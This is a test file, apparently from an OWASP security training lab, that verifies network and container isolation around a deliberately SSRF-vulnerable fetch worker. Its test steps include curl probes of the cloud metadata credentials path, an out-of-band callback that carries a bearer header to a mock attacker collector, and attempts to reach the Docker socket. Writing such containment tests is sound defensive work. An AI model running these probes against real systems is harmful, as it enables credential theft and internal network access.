import { test } from "node:test";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { createServer } from "node:net";
import type { AddressInfo, Server } from "node:net";
import { promisify } from "node:util";
import { clearCollector, compose, inAttacker } from "./helpers.ts";

// The fetch worker's containment, asked from inside the worker (R1, R2, R4): it fetches whatever URL a
// Vulnerable mode is given, so what it can reach is exactly what an SSRF can reach. Everything here
// runs in the `fetcher` container as `node`, with its own curl or a `node -e` connect probe.

const run = promisify(execFile);
const project = process.env["COMPOSE_PROJECT_NAME"] ?? "owasptop10";
const NETS = { backend: `${project}_backend`, imds: `${project}_imds`, internet: `${project}_internet` };
const SUBNETS = ["10.69.0.", "169.254.169.", "198.51.100."];

const inWorker = (...args: string[]) => compose("exec", "-T", "--user", "node", "fetcher", ...args);
/** An ES module run in the worker, with the worker's own modules importable from /app. */
const moduleInWorker = (code: string) => inWorker("node", "--input-type=module", "-e", code);

/**
 * A TCP connect from `service`: prints CONNECTED <ip>, FAILED <code> <ip> (no connection) or DNS <code>
 * (the name does not resolve there), so a test tells a blocked route from a missing name.
 */
const connectFrom = (service: string, host: string, port: number) =>
  compose("exec", "-T", service, "node", "-e", `
const dns = require("node:dns"), net = require("node:net");
const go = (address) => {
  const s = net.connect({ host: address, port: ${port}, timeout: 3000 });
  s.on("connect", () => { console.log("CONNECTED " + address); s.destroy(); process.exit(0); });
  s.on("timeout", () => { console.log("FAILED ETIMEDOUT " + address); process.exit(1); });
  s.on("error", (e) => { console.log("FAILED " + e.code + " " + address); process.exit(1); });
};
if (net.isIP(${JSON.stringify(host)})) go(${JSON.stringify(host)});
else dns.lookup(${JSON.stringify(host)}, (err, address) => { if (err) { console.log("DNS " + err.code); process.exit(2); } go(address); });`);
const fromWorker = (host: string, port: number) => connectFrom("fetcher", host, port);

/** A listener on every host interface, counting connections. */
async function hostListener(): Promise<{ server: Server; port: number; count: () => number }> {
  let connections = 0;
  const server = createServer((s) => {
    connections++;
    s.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "0.0.0.0", resolve));
  return { server, port: (server.address() as AddressInfo).port, count: () => connections };
}

/** Every address `getent ahosts` gives for `name` inside the worker (none when it does not resolve). */
async function workerAddresses(name: string): Promise<string[]> {
  const r = await inWorker("getent", "ahosts", name);
  return [...new Set(r.stdout.split("\n").map((l) => l.trim().split(/\s+/)[0]).filter((a): a is string => !!a))];
}

interface Inspected {
  Config: { User: string; Labels: Record<string, string> };
  Mounts: unknown[];
  HostConfig: {
    Memory: number;
    PidsLimit: number | null;
    ReadonlyRootfs: boolean;
    CapAdd: string[] | null;
    CapDrop: string[] | null;
    SecurityOpt: string[] | null;
    PortBindings: Record<string, unknown> | null;
    Binds: string[] | null;
    Tmpfs: Record<string, string> | null;
    Privileged: boolean;
  };
  NetworkSettings: { Networks: Record<string, { IPAddress: string }> };
}
async function inspectWorker(): Promise<Inspected> {
  const [id] = (await compose("ps", "-q", "fetcher")).stdout.trim().split("\n").filter(Boolean);
  assert.ok(id, "the fetcher container is running");
  return (JSON.parse((await run("docker", ["inspect", id])).stdout) as Inspected[])[0]!;
}

/** Listening TCP sockets in the worker, from /proc (no ss in the image): "a.b.c.d:port" or "v6:…". */
const LISTENERS = `for (const f of ["/proc/net/tcp", "/proc/net/tcp6"]) for (const l of require("fs").readFileSync(f, "utf8").split("\\n").slice(1)) { const p = l.trim().split(/\\s+/); if (p[3] === "0A") console.log(f.endsWith("6") ? "v6:" + p[1] : p[1].split(":")[0].match(/../g).reverse().map((h) => parseInt(h, 16)).join(".") + ":" + parseInt(p[1].split(":")[1], 16)); }`;

test("the fetcher is read-only, node, bounded, on its three networks only, with no mounts, and listens only on 10.69.0.10:4000 and 127.0.0.1:4001", async () => {
  const c = await inspectWorker();
  assert.equal(c.Config.User, "node");
  assert.equal(c.Config.Labels["nordvik.resettable"], "true");
  assert.equal(c.HostConfig.ReadonlyRootfs, true, "read-only");
  assert.equal(c.HostConfig.Privileged, false);
  assert.deepEqual(c.HostConfig.CapDrop, ["ALL"]);
  assert.ok(!c.HostConfig.CapAdd?.length, `adds ${c.HostConfig.CapAdd}`);
  assert.ok(c.HostConfig.SecurityOpt?.includes("no-new-privileges:true"));
  assert.equal(c.HostConfig.Memory, 256 * 1024 ** 2, "memory limit");
  assert.equal(c.HostConfig.PidsLimit, 64, "process limit");
  assert.deepEqual(c.HostConfig.Tmpfs, { "/tmp": "mode=1777,size=16m" });
  assert.ok(!Object.keys(c.HostConfig.PortBindings ?? {}).length, "publishes nothing");
  assert.deepEqual(c.Mounts, [], "no mounts: no Docker socket, no host path");
  assert.ok(!c.HostConfig.Binds?.length, "no binds");
  assert.deepEqual(Object.keys(c.NetworkSettings.Networks).sort(), Object.values(NETS).sort());
  assert.equal(c.NetworkSettings.Networks[NETS.backend]?.IPAddress, "10.69.0.10");
  assert.equal(c.NetworkSettings.Networks[NETS.imds]?.IPAddress, "169.254.169.10");
  assert.equal(c.NetworkSettings.Networks[NETS.internet]?.IPAddress, "198.51.100.10");

  // The kernel's view.
  assert.equal((await inWorker("id", "-u")).stdout.trim(), "1000", "uid 1000");
  const routes = await inWorker("cat", "/proc/net/route");
  const destinations = routes.stdout.trim().split("\n").slice(1).map((l) => l.trim().split(/\s+/)[1]);
  assert.ok(!destinations.includes("00000000"), `no default route: ${routes.stdout}`);
  // Only its three /24s (little-endian hex in /proc): 10.69.0.0, 169.254.169.0, 198.51.100.0.
  assert.deepEqual([...destinations].sort(), ["0000450A", "00A9FEA9", "006433C6"].sort(), routes.stdout);
  const write = await inWorker("sh", "-c", "touch /app/x 2>&1; touch /etc/x 2>&1");
  assert.match(write.stdout, /Read-only file system/, write.stdout);
  const listeners = (await inWorker("node", "-e", LISTENERS)).stdout.trim().split("\n").filter((l) => l && !l.startsWith("127.0.0.11:")); // Docker's DNS
  assert.deepEqual(listeners.sort(), ["10.69.0.10:4000", "127.0.0.1:4001"], `listening sockets: ${listeners.join(", ")}`);
  assert.match((await inWorker("curl", "--version")).stdout, /^curl 7\.88\./, "Debian 12's curl");
});

test("positive controls: the worker reaches Ops, Redis, the metadata service and the partner sites, by address and by name", async () => {
  for (const [host, port] of [
    ["10.69.0.20", 80],
    ["admin.nordvik.internal", 80],
    ["10.69.0.21", 6379],
    ["cache.nordvik.internal", 6379],
    ["169.254.169.254", 80],
    ["instance-data", 80],
    ["198.51.100.80", 80],
    ["www.fjallgear.example", 80],
    ["hooks.ledgerly.example", 80],
  ] as const) {
    const r = await fromWorker(host, port);
    assert.match(r.stdout, /^CONNECTED /m, `${host}:${port}: ${r.stdout}${r.stderr}`);
  }
  const page = await inWorker("curl", "-s", "-m", "3", "http://169.254.169.254/latest/meta-data/iam/security-credentials/");
  assert.equal(page.code, 0, page.stderr);
  // The collector's public listener (R10): the attacker's "public server".
  const collector = await fromWorker("198.51.100.20", 8000);
  assert.match(collector.stdout, /^CONNECTED /m, `collector: ${collector.stdout}`);
});

test("the collector's public listener serves only /oob/: no loot, no log, no pages, no state-changing POST", async () => {
  await clearCollector();
  for (const path of ["/log.txt", "/", "/k.js", "/c?x=1", "/k", "/pages/outlet.css", "/csrf/x/vulnerable", "/phish/portal/vulnerable", "/oob", "/oobx"]) {
    const r = await inWorker("curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code}", `http://198.51.100.20:8000${path}`);
    assert.equal(r.stdout, "404", `${path}: ${r.stdout}${r.stderr}`);
  }
  for (const path of ["/c", "/k", "/phish/portal/vulnerable", "/log.txt"]) {
    const r = await inWorker("curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code}", "-X", "POST", "-d", "x=1", `http://198.51.100.20:8000${path}`);
    assert.equal(r.stdout, "404", `POST ${path}: ${r.stdout}`);
  }
  const ok = await inWorker("curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code}", "http://198.51.100.20:8000/oob/x");
  assert.equal(ok.stdout, "200");
  // The 404s above left nothing in the log (the other lessons' loot stays unreachable and unwritten).
  const log = await inAttacker(["grep -c -E 'GET /(c|k)|POST /' ~/collector.log || true"]);
  assert.equal(log.stdout.trim(), "0", log.stdout);
});

test("the worker reaches no 10.68.0.x address on any lab port", async () => {
  for (let host = 1; host <= 30; host++) {
    for (const port of [3000, 7681, 8000, 8080]) {
      const r = await fromWorker(`10.68.0.${host}`, port);
      assert.match(r.stdout, /^FAILED /m, `10.68.0.${host}:${port}: ${r.stdout}`);
    }
  }
});

test("an out-of-band callback from the worker reaches the collector's /oob/ log with the worker's address", async () => {
  const tag = `probe-${Date.now()}`;
  const r = await inWorker("curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code}", "-H", "Authorization: Bearer DEMO-NOT-REAL", `http://198.51.100.20:8000/oob/${tag}`); // secret-scan:allow
  assert.equal(r.stdout, "200", r.stderr);
  const log = await inAttacker(["grep -F /oob/" + tag + " ~/collector.log"]);
  assert.match(log.stdout, /GET \/oob\/probe-\d+ from=198\.51\.100\.10 ua=\[curl\/7\.88\.\d+\] auth=\[Bearer DEMO-NOT-REAL\]/, log.stdout); // secret-scan:allow
});

test("the worker reaches no presenter, gateway, front, control or nordvik address", async () => {
  const gatewayNordvik = (
    await run("docker", ["inspect", "--format", `{{(index .NetworkSettings.Networks "${project}_nordvik").IPAddress}}`, `${project}-gateway-1`])
  ).stdout.trim();
  assert.match(gatewayNordvik, /^10\.68\.0\.\d+$/, "the gateway's nordvik address");
  for (const [host, port] of [
    ["10.68.0.10", 8079], // the presenter's trace intake
    ["10.67.0.10", 8080], // the presenter's public app
    ["10.66.0.10", 8080], // the presenter on control
    ["10.66.0.20", 7000], // the resetter
    ["10.67.0.2", 8080], // the gateway on front
    [gatewayNordvik, 8081], // the gateway on nordvik
    ["10.68.0.20", 8000], // the attacker's collector on nordvik
    ["10.67.0.20", 7681], // the attacker's terminal
    ["10.67.0.20", 7001], // the attacker's keys service
    ["10.68.0.11", 3000], // the shop
    ["10.68.0.12", 3000], // the portal on nordvik
    ["10.68.0.13", 8080], // the intranet
    ["10.68.0.14", 7002], // the victim bot
    ["10.68.0.15", 8025], // the mail catcher
  ] as const) {
    const r = await fromWorker(host, port);
    assert.match(r.stdout, /^FAILED /m, `${host}:${port}: ${r.stdout}${r.stderr}`);
  }
  // By Compose name: none of them resolves on the worker's networks (or, if one did, it fails to connect).
  for (const name of ["presenter", "gateway", "resetter", "attacker", "shop", "intranet", "victim", "mail", "mysql", "postgres", "mongo"]) {
    const r = await fromWorker(name, 80);
    assert.match(r.stdout, /^(DNS |FAILED )/m, `${name}: ${r.stdout}`);
  }
  // The trace intake by curl as well, the way a Vulnerable mode would post to it.
  const post = await inWorker("sh", "-c", "curl -s --connect-timeout 2 -m 3 -o /dev/null -X POST -H 'Content-Type: application/json' -d '{}' http://10.68.0.10:8079/api/trace; echo EXIT $?");
  assert.match(post.stdout, /EXIT (7|28)\b/, post.stdout);
});

test("the worker reaches no internet and resolves no outside name", async () => {
  for (const [host, port] of [["1.1.1.1", 80], ["1.1.1.1", 443], ["8.8.8.8", 53]] as const) {
    const r = await fromWorker(host, port);
    assert.match(r.stdout, /^FAILED /m, `${host}:${port}: ${r.stdout}`);
  }
  for (const name of ["example.com", "www.google.com"]) {
    assert.deepEqual(await workerAddresses(name), [], `${name} resolves in the worker`);
    const r = await fromWorker(name, 80);
    assert.match(r.stdout, /^DNS /m, `${name}: ${r.stdout}`);
  }
  const curl = await inWorker("sh", "-c", "curl -s --connect-timeout 2 -m 3 -o /dev/null https://example.com/; echo EXIT $?");
  assert.match(curl.stdout, /EXIT (6|7|28)\b/, curl.stdout);
});

test("the worker reaches no listener on the host", async () => {
  const { server, port, count } = await hostListener();
  try {
    // With inhibit_ipv4 no bridge has a host address, so each network's first address is empty.
    for (const host of ["10.69.0.1", "169.254.169.1", "198.51.100.1"]) {
      const r = await fromWorker(host, port);
      assert.match(r.stdout, /^FAILED /m, `${host}:${port}: ${r.stdout}`);
    }
    // Docker Desktop's names for the host. Where they resolve, only a failed connect passes.
    for (const name of ["host.docker.internal", "gateway.docker.internal"]) {
      const r = await fromWorker(name, port);
      assert.match(r.stdout, /^(FAILED |DNS )/m, `${name}:${port}: ${r.stdout}`);
    }
    assert.equal(count(), 0, "nothing reached the host listener");
  } finally {
    server.close();
  }
});

test("a redirect to the host gateway address fails", async () => {
  const { server, port, count } = await hostListener();
  try {
    for (const target of [`http://10.69.0.1:${port}/`, `http://host.docker.internal:${port}/`, `http://198.51.100.1:${port}/`]) {
      const url = `http://www.fjallgear.example/out?url=${encodeURIComponent(target)}`;
      const r = await inWorker("sh", "-c", `curl -s -L --max-redirs 5 --connect-timeout 2 -m 4 -o /dev/null -w '%{num_redirects}' --url '${url}'; echo " EXIT $?"`);
      // One redirect followed (the open redirect works), then no connection at the target.
      assert.match(r.stdout, /^1 EXIT (6|7|28)\b/, `${target}: ${r.stdout}`);
    }
    assert.equal(count(), 0, "nothing reached the host listener");
  } finally {
    server.close();
  }
});

test("DNS rebinding cannot reach the host: every name the worker resolves is inside its three subnets, or fails to connect", async () => {
  const { server, port, count } = await hostListener();
  try {
    const names = [
      "host.docker.internal",
      "gateway.docker.internal",
      "admin.nordvik.internal",
      "cache.nordvik.internal",
      "instance-data",
      "www.fjallgear.example",
      "www.ledgerly.example",
      "hooks.ledgerly.example",
      "invoices.ledgerly.example",
    ];
    const aliases = names.slice(2);
    for (const name of names) {
      const addresses = await workerAddresses(name);
      if (aliases.includes(name)) assert.ok(addresses.length > 0, `${name} resolves`);
      for (const address of addresses) {
        if (SUBNETS.some((s) => address.startsWith(s))) continue;
        for (const p of [port, 80, 443]) {
          const r = await fromWorker(address, p);
          assert.match(r.stdout, /^FAILED /m, `${name} → ${address}:${p}: ${r.stdout}`);
        }
      }
    }
    assert.equal(count(), 0, "nothing reached the host listener");
  } finally {
    server.close();
  }
});

test("no Docker socket: file:// and --unix-socket find none, and the container has no mounts", async () => {
  for (const url of ["file:///var/run/docker.sock", "file:///run/docker.sock"]) {
    const r = await inWorker("sh", "-c", `curl -s -m 3 -o /dev/null --url ${url}; echo EXIT $?`);
    assert.match(r.stdout, /EXIT 37\b/, `${url}: ${r.stdout}`); // 37: could not read the file
  }
  for (const sock of ["/var/run/docker.sock", "/run/docker.sock"]) {
    const r = await inWorker("sh", "-c", `curl -s -m 3 -o /dev/null --unix-socket ${sock} http://localhost/_ping; echo EXIT $?`);
    assert.match(r.stdout, /EXIT 7\b/, `${sock}: ${r.stdout}`);
  }
  assert.notEqual((await inWorker("test", "-e", "/var/run/docker.sock")).code, 0);
  assert.deepEqual((await inspectWorker()).Mounts, []);
});

test("only the portal may call the worker: from Ops a fetch is 403, and the API is bound to its backend address", async () => {
  const fromOps = await compose("exec", "-T", "ops", "node", "-e",
    `fetch("http://10.69.0.10:4000/v/ssrf-link-preview/vulnerable/fetch",{method:"POST",headers:{"content-type":"application/json"},body:JSON.stringify({feature:"preview",url:"http://10.69.0.20/",customer:"anna"}),signal:AbortSignal.timeout(3000)}).then(r=>console.log("STATUS "+r.status),e=>console.log("FAILED "+(e.cause?.code??e.name)))`);
  assert.match(fromOps.stdout, /STATUS 403/, fromOps.stdout + fromOps.stderr);
  // On internet and imds nothing listens: partner (198.51.100.80) and metadata (169.254.169.254) are refused.
  const fromPartner = await connectFrom("partner", "198.51.100.10", 4000);
  assert.match(fromPartner.stdout, /^FAILED ECONNREFUSED /m, `partner: ${fromPartner.stdout}`);
  const fromMetadata = await connectFrom("metadata", "169.254.169.10", 4000);
  assert.match(fromMetadata.stdout, /^FAILED ECONNREFUSED /m, `metadata: ${fromMetadata.stdout}`);
  // The attacker, on internet at 198.51.100.20: refused.
  const attacker = await inAttacker(["curl -s --connect-timeout 3 -m 4 -o /dev/null http://198.51.100.10:4000/healthz; echo EXIT $?"]);
  assert.match(attacker.stdout, /EXIT 7\b/, `attacker: ${attacker.stdout}`);
});

test("the status page is loopback only", async () => {
  const fromOps = await connectFrom("ops", "10.69.0.10", 4001);
  assert.match(fromOps.stdout, /^FAILED ECONNREFUSED /m, `ops: ${fromOps.stdout}`);
  const fromPartner = await connectFrom("partner", "198.51.100.10", 4001);
  assert.match(fromPartner.stdout, /^FAILED ECONNREFUSED /m, `partner: ${fromPartner.stdout}`);
  const inside = await inWorker("curl", "-s", "-m", "3", "http://127.0.0.1:4001/internal/status");
  assert.equal(
    inside.stdout,
    "Nordvik fetch worker · status · queue 0 · cache cache.nordvik.internal:6379 · Ledgerly key DEMO-LEDGERLY-API-KEY-NOT-REAL", // secret-scan:allow
  );
});

test("Review Focus 4: a slow or huge answer is cut off by runCurl (5 s, 1 MiB) and by getPinned (3 s, the cap)", async () => {
  const r = await moduleInWorker(`
import { runCurl } from "/app/targets/fetcher/src/curl.ts";
import { getPinned, resolveChecked } from "/app/targets/fetcher/src/guard.ts";
const out = {};
const slow = await runCurl(["-s", "-S"], "http://www.fjallgear.example/media/slow");
out.curlSlow = { ok: slow.ok, error: slow.error, ms: slow.ms };
const huge = await runCurl(["-s", "-S"], "http://www.fjallgear.example/media/huge.bin");
out.curlHuge = { ok: huge.ok, error: huge.error, bytes: huge.body.length, ms: huge.ms };
const pin = await resolveChecked("www.fjallgear.example");
out.pin = pin;
let t = Date.now();
out.pinnedSlow = { r: await getPinned(new URL("http://www.fjallgear.example/media/slow"), pin, { timeoutMs: 3000, maxBytes: 65536 }), ms: Date.now() - t };
t = Date.now();
out.pinnedHuge = { r: await getPinned(new URL("http://www.fjallgear.example/media/huge.bin"), pin, { timeoutMs: 3000, maxBytes: 65536 }), ms: Date.now() - t };
console.log(JSON.stringify(out));`);
  assert.equal(r.code, 0, r.stderr);
  const out = JSON.parse(r.stdout) as {
    curlSlow: { ok: boolean; error: string; ms: number };
    curlHuge: { ok: boolean; error: string; bytes: number; ms: number };
    pin: { address: string; family: number };
    pinnedSlow: { r: unknown; ms: number };
    pinnedHuge: { r: unknown; ms: number };
  };
  assert.equal(out.curlSlow.ok, false);
  assert.match(out.curlSlow.error, /\(28\)|timed out/i, out.curlSlow.error);
  assert.ok(out.curlSlow.ms >= 4900 && out.curlSlow.ms < 6000, `curl slow ${out.curlSlow.ms} ms`);
  assert.deepEqual([out.curlHuge.ok, out.curlHuge.error], [false, "too large"]);
  assert.ok(out.curlHuge.bytes <= 1024 * 1024, `${out.curlHuge.bytes}`);
  assert.deepEqual(out.pin, { address: "198.51.100.80", family: 4 });
  assert.deepEqual(out.pinnedSlow.r, { error: "timeout" });
  assert.ok(out.pinnedSlow.ms >= 2900 && out.pinnedSlow.ms < 3500, `pinned slow ${out.pinnedSlow.ms} ms`);
  assert.deepEqual(out.pinnedHuge.r, { error: "too-large" });
});

test("Review Focus 4: /healthz answers within 500 ms during four slow fetches, the fifth queues, and the 33rd queued gets 503", { timeout: 60_000 }, async () => {
  // A second worker API in the worker's container (same code, a probe variant whose handler is a
  // plain runCurl of /media/slow), on its loopback, so the real API's empty registry stays empty.
  const r = await moduleInWorker(`
import { createFetcher } from "/app/targets/fetcher/src/server.ts";
import { runCurl, slots } from "/app/targets/fetcher/src/curl.ts";
const handler = async () => {
  const c = await runCurl(["-s"], "http://www.fjallgear.example/media/slow");
  return { kind: "refused", message: c.error ?? "done", trace: [] };
};
const server = createFetcher({ registry: { probe: { vulnerable: handler } }, clients: new Set(["127.0.0.1"]) });
await new Promise((resolve) => server.listen(4002, "127.0.0.1", resolve));
const call = () => fetch("http://127.0.0.1:4002/v/probe/vulnerable/fetch", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ feature: "preview", url: "http://www.fjallgear.example/media/slow", customer: "anna" }) });
const settled = [];
const track = (p) => { const entry = { status: undefined }; p.then((res) => (entry.status = res.status)); settled.push(entry); return p; };
for (let i = 0; i < 4; i++) track(call());
await new Promise((r) => setTimeout(r, 400));
const out = { queuedAfterFour: slots.queued };
let t = Date.now();
const health = await fetch("http://127.0.0.1:4002/healthz");
out.health = { status: health.status, ms: Date.now() - t };
t = Date.now();
const real = await fetch("http://10.69.0.10:4000/healthz");
out.realHealth = { status: real.status, ms: Date.now() - t };
track(call());
await new Promise((r) => setTimeout(r, 200));
out.queuedAfterFive = slots.queued;
for (let i = 0; i < 31; i++) track(call());
await new Promise((r) => setTimeout(r, 400));
out.queuedFull = slots.queued;
const over = await call();
out.over = { status: over.status, body: await over.json() };
out.earlyStatuses = settled.map((e) => e.status ?? null).filter((s) => s !== null);
console.log(JSON.stringify(out));
process.exit(0);`);
  assert.equal(r.code, 0, r.stderr);
  const out = JSON.parse(r.stdout) as {
    queuedAfterFour: number;
    health: { status: number; ms: number };
    realHealth: { status: number; ms: number };
    queuedAfterFive: number;
    queuedFull: number;
    over: { status: number; body: unknown };
    earlyStatuses: number[];
  };
  assert.equal(out.queuedAfterFour, 0, "four run at once, none waits");
  assert.equal(out.health.status, 200);
  assert.ok(out.health.ms < 500, `healthz took ${out.health.ms} ms during four slow fetches`);
  assert.equal(out.realHealth.status, 200);
  assert.ok(out.realHealth.ms < 500, `the real API's healthz took ${out.realHealth.ms} ms`);
  assert.equal(out.queuedAfterFive, 1, "the fifth waits");
  assert.equal(out.queuedFull, 32, "thirty-two wait");
  assert.deepEqual(out.over, { status: 503, body: { error: "busy" } }, "the 33rd queued request is refused");
  assert.deepEqual(out.earlyStatuses, [], "no slow fetch had finished yet (each takes curl's 5 s)");
});

// ---- the portal's second interface (Task 5): backend gives it the worker and Redis, and nothing else ----

test("the portal is on nordvik, backend and ai only, with no default route, and serves only on its nordvik address and loopback", async () => {
  const [id] = (await compose("ps", "-q", "portal")).stdout.trim().split("\n").filter(Boolean);
  assert.ok(id, "the portal container is running");
  const [c] = JSON.parse((await run("docker", ["inspect", id])).stdout) as Inspected[];
  assert.deepEqual(Object.keys(c!.NetworkSettings.Networks).sort(), [`${project}_ai`, `${project}_backend`, `${project}_nordvik`]);
  assert.equal(c!.NetworkSettings.Networks[NETS.backend]?.IPAddress, "10.69.0.12");
  assert.equal(c!.NetworkSettings.Networks[`${project}_nordvik`]?.IPAddress, "10.68.0.12");
  // The LLM lab's ai network: the portal calls the model there and listens on nothing there (below).
  assert.equal(c!.NetworkSettings.Networks[`${project}_ai`]?.IPAddress, "10.73.0.12");
  assert.equal(c!.HostConfig.ReadonlyRootfs, true);
  assert.deepEqual(c!.HostConfig.CapDrop, ["ALL"]);
  assert.ok(!Object.keys(c!.HostConfig.PortBindings ?? {}).length, "publishes nothing");
  assert.deepEqual(c!.Mounts, [], "no mounts");
  // The kernel's view: no default route, only the portal's three /24s (little-endian hex: 10.68.0.0, 10.69.0.0, 10.73.0.0).
  const routes = await compose("exec", "-T", "portal", "cat", "/proc/net/route");
  const destinations = routes.stdout.trim().split("\n").slice(1).map((l) => l.trim().split(/\s+/)[1]);
  assert.ok(!destinations.includes("00000000"), `a default route: ${routes.stdout}`);
  assert.deepEqual([...destinations].sort(), ["0000440A", "0000450A", "0000490A"], routes.stdout);
  const listeners = (await compose("exec", "-T", "portal", "node", "-e", LISTENERS)).stdout.trim().split("\n").filter((l) => l && !l.startsWith("127.0.0.11:"));
  // A02 adds portal.nordvik.example's :80 and :443, on the same nordvik address (nothing on 10.69.0.12). A06's lodash
  // lesson adds its three per-mode children (R9), on loopback only: the portal proxies to them, nothing else reaches them.
  const LODASH_CHILDREN = ["127.0.0.1:3201", "127.0.0.1:3202", "127.0.0.1:3203"];
  assert.deepEqual(listeners.sort(), ["10.68.0.12:3000", "10.68.0.12:443", "10.68.0.12:80", "127.0.0.1:3000", ...LODASH_CHILDREN].sort(), `listening sockets: ${listeners.join(", ")}`);
});

test("the portal's backend interface gives it no route to the host, the internet, front or control, and reaches only the lab's own hosts", async () => {
  const host = await hostListener();
  try {
    // Positive controls: the probe does connect where a route exists (the worker, Ops, Redis; the shop on nordvik).
    for (const [address, port] of [["10.69.0.10", 4000], ["10.69.0.20", 80], ["10.69.0.21", 6379], ["10.68.0.11", 3000]] as const) {
      const r = await connectFrom("portal", address, port);
      assert.match(r.stdout, /^CONNECTED /m, `${address}:${port}: ${r.stdout}`);
    }
    for (const [address, port] of [
      ["1.1.1.1", 443],
      ["198.51.100.20", 8000], // the attacker's public address: not on the portal's networks
      ["198.51.100.80", 80],
      ["169.254.169.254", 80],
      ["10.69.0.1", host.port], // backend's gateway address, where a host listener would sit (no host address there)
      ["10.68.0.1", host.port],
      ["10.67.0.10", 8080], // the presenter's front address
      ["10.67.0.2", 8082],
      ["10.66.0.20", 7000], // the resetter on control
      ["10.66.0.10", 8080],
    ] as const) {
      const r = await connectFrom("portal", address, port);
      assert.match(r.stdout, /^FAILED /m, `${address}:${port}: ${r.stdout}`);
    }
    for (const name of ["host.docker.internal", "gateway.docker.internal", "example.com"]) {
      const r = await connectFrom("portal", name, host.port);
      assert.match(r.stdout, /^(FAILED|DNS) /m, `${name}: ${r.stdout}`);
    }
    assert.equal(host.count(), 0, "nothing reached the host listener");
  } finally {
    host.server.close();
  }
});

test("the attacker's processes run as uid 1000 with no effective capability and no-new-privileges, so NET_ADMIN and NET_RAW (cap_add) are not usable", async () => {
  // Every process in the box (ttyd, the tmux server and clients, the shells, keys.py), read from /proc.
  const loop = 'for p in /proc/[0-9]*; do awk -v c="$(cat $p/comm)" \'/^Uid/{u=$2} /^CapEff/{e=$2} /^CapPrm/{m=$2} /^CapAmb/{a=$2} /^NoNewPrivs/{n=$2} END{print c, u, e, m, a, n}\' $p/status; done';
  const r = await inAttacker([loop]);
  const rows = r.stdout.split("\n").filter(Boolean);
  assert.ok(rows.length >= 3, r.stdout);
  for (const row of rows) assert.match(row, / 1000 0+ 0+ 0+ 1$/, `a process with privileges: ${row}`);
  // And the two things those capabilities would allow, refused for the shell.
  const raw = await inAttacker(['python3 -c "import socket; socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)" 2>&1 | tail -1']);
  assert.match(raw.stdout, /PermissionError|Operation not permitted/, raw.stdout);
  const link = await inAttacker(["ip link add nvtest0 type dummy 2>&1 | tail -1"]);
  assert.match(link.stdout, /Operation not permitted|Permission denied|RTNETLINK/, link.stdout);
});
